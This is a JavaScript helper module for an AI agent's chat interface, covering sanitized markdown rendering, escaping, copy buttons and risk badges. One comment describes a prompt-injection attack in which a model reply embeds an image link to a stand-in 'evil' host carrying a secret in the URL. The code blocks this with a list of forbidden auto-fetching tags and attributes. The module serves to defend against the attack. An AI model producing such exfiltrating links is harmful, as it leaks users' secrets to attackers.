/* Shared DOM + fetch helpers.

   Security invariant (applies to every module): untrusted content (tool args,
   tool results, model output, session titles, memory) reaches the DOM ONLY via
   textContent or sanitized markdown (renderMd = marked → DOMPurify, then the
   wrap splices — static literals over DOMPurify's own output, never over
   untrusted text). Never assign innerHTML from such content directly. */

export const $ = (sel, root = document) => root.querySelector(sel);

// GFM's del rule fires on single ~ pairs, striking out "~5 ... ~10" prose.
// Require the explicit ~~text~~ form; single tildes render literally.
if (window.marked) {
  marked.use({
    tokenizer: {
      del(src) {
        const m = /^~~(?=[^\s~])([\s\S]*?[^\s~])~~(?=[^~]|$)/.exec(src);
        if (!m) return undefined; // no token → plain text. NEVER `false`: that falls back to GFM's single-tilde del
        return { type: "del", raw: m[0], text: m[1], tokens: this.lexer.inlineTokens(m[1]) };
      },
    },
  });
}

export const api = async (path, opts) => {
  const r = await fetch(path, opts);
  if (!r.ok) {
    let detail = r.statusText;
    try {
      const j = await r.json();
      if (j && j.detail) detail = typeof j.detail === "string" ? j.detail : JSON.stringify(j.detail);
    } catch (_) { /* non-JSON error body */ }
    throw new Error(`${r.status} ${detail}`);
  }
  return r.json();
};

export function esc(s) {
  return String(s ?? "").replace(/[&<>"]/g, (c) =>
    ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;" }[c])
  );
}

// Small safe-DOM helpers (textContent, never innerHTML).
export function el(tag, cls, text) {
  const e = document.createElement(tag);
  if (cls) e.className = cls;
  if (text != null) e.textContent = text;
  return e;
}

// Assistant prose only — sanitized. Tool args/results NEVER pass through here.
// FORBID the auto-fetching subresource tags: a prompt-injected reply could emit
// `![x](https://evil/?d=<secret>)` and the browser would GET it on render,
// exfiltrating whatever rode the URL. The served CSP (img-src 'self') is the
// browser-enforced backstop; this strips the node at the sanitizer so it never
// reaches the DOM even if the CSP is ever loosened. The chat UI renders no
// images, so nothing legitimate is lost. Keep both halves in lockstep: only the
// CSP half is pinned (test_gateway); this FORBID list has NO pin — re-check by hand.
const _NO_FETCH_TAGS = ["img", "picture", "source", "video", "audio", "svg", "math"];
const _NO_FETCH_ATTR = ["srcset", "poster", "background", "ping"];

// The Copy button's resting glyph: two overlapping rounded-square outlines
// (the copy mark), stroke-only so it reads on any theme. Static trusted
// markup — spliced AFTER DOMPurify, never model text. End tags are EXPLICIT
// (`<rect …></rect>`, never `<rect …/>`): the fragment serializer emits
// `<rect …></rect>`, and stream_md's 3g golden needs renderMd's raw string
// to survive an innerHTML round-trip byte-identically (measured: the
// self-closing form reddens it).
const _COPY_ICON =
  '<svg class="md-copy-i" viewBox="0 0 24 24" fill="none" stroke="currentColor"' +
  ' stroke-width="2.25" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true">' +
  '<rect x="9" y="9" width="12" height="12" rx="2"></rect>' +
  '<path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"></path></svg>';

export function renderMd(text) {
  if (window.marked && window.DOMPurify) {
    try {
      let html = DOMPurify.sanitize(
        marked.parse(text || "", { breaks: true, gfm: true }),
        { FORBID_TAGS: _NO_FETCH_TAGS, FORBID_ATTR: _NO_FETCH_ATTR },
      );
      // BOTH wraps run over DOMPurify's output only — the inserted markup is a
      // static literal. DOMPurify parses to a DOM and returns serialized
      // innerHTML, which escapes < in text nodes AND in attribute values, so a
      // <table …> or <pre …> matched here is always a real (already-sanitized)
      // element — a marked table or fenced block, or a raw-HTML <table>/<pre>
      // (deliberately wrapped too). A literal "&lt;table&gt;" or "&lt;pre&gt;"
      // in the text reaches us escaped and never matches. The ORDER is pinned:
      // the table replace stays the FIRST html.replace in this function — the
      // table pin reads the first match.
      // Wide tables scroll via a wrapper div (see .md-table-wrap in chat.css):
      // display:block on the table itself destroys cell alignment. [^>]* also
      // catches raw-HTML tables that carry attributes; GFM's own tables never
      // do (alignment rides the th/td).
      html = html.replace(/<table[^>]*>[\s\S]*?<\/table>/g,
        (m) => `<div class="md-table-wrap">${m}</div>`);
      // Every code block gets a Copy button (BK-056, styled in copybar.css):
      // the button sits beside the <pre> inside the wrap, so the pre's
      // horizontal scroll never carries it away. The button is ICON-ONLY
      // (2026-11-21, the user: the "Copy" text chip was awkwardly large on
      // the phone — "half the size ish, a square outline"): a 32px chip
      // holding _COPY_ICON, the glyph aria-hidden like any decorative icon,
      // with the button carrying the accessible name. The ack swaps the
      // GLYPH (codecopy.js), never the chip or the button, so neither box
      // can grow over the code. The non-greedy match is safe
      // because DOMPurify serializes balanced markup — a "&lt;/pre&gt;" in
      // text or in an attribute value cannot close a block (measured:
      // scratch/plans/bk-056-notes.md).
      return html.replace(/<pre[^>]*>[\s\S]*?<\/pre>/g,
        (m) => `<div class="md-code-wrap"><button type="button" class="md-copy" aria-label="Copy code"><span class="md-copy-chip">${_COPY_ICON}</span></button>${m}</div>`);
    } catch (_) { /* fall through to plain text */ }
  }
  return esc(text || "");
}

// Screen-reader announcements via the visually-hidden #sr-status live region.
export function announce(msg) { const r = $("#sr-status"); if (r) r.textContent = msg; }

// Shared panel-loader scaffold: fetch a list, clear the container, render one
// card per item (renderCard must build nodes via el/textContent — never
// innerHTML-interpolate model text). Panels with grouping or side effects
// (loadTools, loadApprovals) stay hand-rolled.
export async function loadCards(container, path, renderCard, emptyMsg) {
  const items = await api(path).catch(() => []);
  container.innerHTML = "";
  if (!items.length) { container.appendChild(el("div", "empty", emptyMsg)); return; }
  for (const it of items) container.appendChild(renderCard(it));
  return items;
}

/* ---- risk badges (shared by approvals + tools-security) ---- */
const RISK = {
  READ_ONLY: ["read", "read"],
  MUTATING_LOCAL: ["local change", "local"],
  OUTWARD: ["sends out", "outward"],
  DESTRUCTIVE: ["destructive", "destructive"],
};
export function riskBadge(cls) {
  const [label, klass] = RISK[cls] || ["unknown", "unknown"];
  return `<span class="risk ${klass}">${esc(label)}</span>`;
}
